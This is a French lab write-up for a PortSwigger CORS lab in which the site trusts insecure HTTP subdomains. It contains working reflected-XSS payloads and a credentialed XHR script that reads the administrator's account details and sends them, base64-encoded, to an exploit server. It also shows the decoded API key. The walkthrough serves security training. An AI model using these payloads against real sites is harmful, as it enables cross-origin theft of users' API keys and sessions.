---
icon: shuffle
---

# CORS avec protocoles non sécurisés de confiance

### CORS vulnerability with trusted insecure protocols

{% embed url="https://portswigger.net/web-security/cors/lab-breaking-https-attack" %}

Le site a une configuration CORS vulnérable : il fait confiance à tous les **sous-domaines**, même lorsqu’ils utilisent **HTTP**. L’objectif est de récupérer la clé API de l’administrateur via CORS et de l’exfiltrer vers le serveur d’exploit.

Identifiants fournis : `wiener:peter`.Le site a une configuration CORS vulnérable : il fait confiance à tous les **sous-domaines**, même lorsqu’ils utilisent **HTTP**. L’objectif est de récupérer la clé API de l’administrateur via CORS et de l’exfiltrer vers le serveur d’exploit.

Identifiants fournis : `wiener:peter`.

#### Constatations

* Le domaine racine est accepté en **HTTP** :

{% code overflow="wrap" %}
```html
Origin: http://0a550036047e216980caa86b00fb0073.web-security-academy.net
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{753528B9-5C90-4408-9586-F6637353734E}.png" alt=""><figcaption></figcaption></figure>

Les **sous-domaines** en HTTP sont également acceptés :

{% code overflow="wrap" %}
```
Origin: http://jord4n.0a550036047e216980caa86b00fb0073.web-security-academy.net
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{57F2E23A-5484-40D4-8C5A-8906831F81CD}.png" alt=""><figcaption></figcaption></figure>

Sous-domaine repéré via “check stock” :

{% code overflow="wrap" %}
```html
https://stock.0a550036047e216980caa86b00fb0073.web-security-academy.net/?productId=1&storeId=1
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{80D49520-3E5E-495C-A92D-68219230C80D}.png" alt=""><figcaption></figcaption></figure>

Ce point reflète `productId` → **injection HTML/JS** possible :

```html
?productId=test&storeId=1
```

<figure><img src="../../.gitbook/assets/{ED081033-61A4-462A-B337-F4FA02C27E26}.png" alt=""><figcaption></figcaption></figure>

```html
?productId=<h1>hello</h1>&storeId=1
?productId=<script>alert(0)</script>&storeId=1
```

<figure><img src="../../.gitbook/assets/{B0C89E2A-DE59-44A0-B3C1-EDADA8CA1EFD}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{09CEDAD3-B9FB-430C-AEC1-5E4B705090F5}.png" alt=""><figcaption></figcaption></figure>

#### Exploitation (lecture de /accountDetails et exfiltration)

Script XHR utilisé (envoyé via le sous-domaine) :

```javascript
<script>
  var req=new XMLHttpRequest();
  req.onload = function(){
     location = 'https://exploit-0a1d009204a3210b802ca7e301e500cd.exploit-server.net/?apiKey=' %2b btoa(req.responseText);
};
  req.open('GET', 'https://0a550036047e216980caa86b00fb0073.web-security-academy.net/accountDetails', true);
  req.withCredentials = true;
  req.send();
</script>
```

Injection du script dans le paramètre `productId` du sous-domaine vulnérable :

```javascript
https://stock.0a550036047e216980caa86b00fb0073.web-security-academy.net/?productId=<script>
  var req=new XMLHttpRequest();
  req.onload = function(){
     location = 'https://exploit-0a1d009204a3210b802ca7e301e500cd.exploit-server.net/?apiKey=' %2b btoa(req.responseText);
};
  req.open('GET', 'https://0a550036047e216980caa86b00fb0073.web-security-academy.net/accountDetails', true);
  req.withCredentials = true;
  req.send();
</script>&storeId=1
```

Redirection vers l’URL d’exploit avec la variable `apiKey` contenant la réponse encodée.

<figure><img src="../../.gitbook/assets/{1831EA33-51C0-474F-81CA-62F01D01AA52}.png" alt=""><figcaption></figcaption></figure>

#### Charge utile envoyée à la victime (version URL-encodée)

```javascript
<script>
document.location = 'http://stock.0a550036047e216980caa86b00fb0073.web-security-academy.net/?productId=%3Cscript%3Evar%20req=new%20XMLHttpRequest();req.onload=function(){location=%27https://exploit-0a1d009204a3210b802ca7e301e500cd.exploit-server.net/?apiKey=%27%2bbtoa(req.responseText);};req.open(%27GET%27,%27https://0a550036047e216980caa86b00fb0073.web-security-academy.net/accountDetails%27,true);req.withCredentials=true;req.send();%3C\/script%3E&storeId=1';
</script>
```

* Réception de l’API key sur le serveur d’exploit via le paramètre `apiKey`.

<figure><img src="../../.gitbook/assets/{8A3DE62E-6543-4074-BCEB-34162FD66695}.png" alt=""><figcaption></figcaption></figure>

* Décodage effectué avec :

```bash
echo -n "ewogICJ1c2VybmFtZSI6ICJhZG1pbmlzdHJhdG9yIiwKICAiZW1haWwiOiAiIiwKICAiYXBpa2V5IjogIllUY0ViOFFLb3F1SE90MTJ4bGt1M1ZoYTlFNk0wbDJIIiwKICAic2Vzc2lvbnMiOiBbCiAgICAiZ25yTGM2UDVEb01uQmxyUTczQ3l6SldBUnJzTXJpYlciCiAgXQp9" | base64 -d
```

<figure><img src="../../.gitbook/assets/{A9A610D7-9469-41E0-917E-99EBFCA3DEB4}.png" alt=""><figcaption></figcaption></figure>
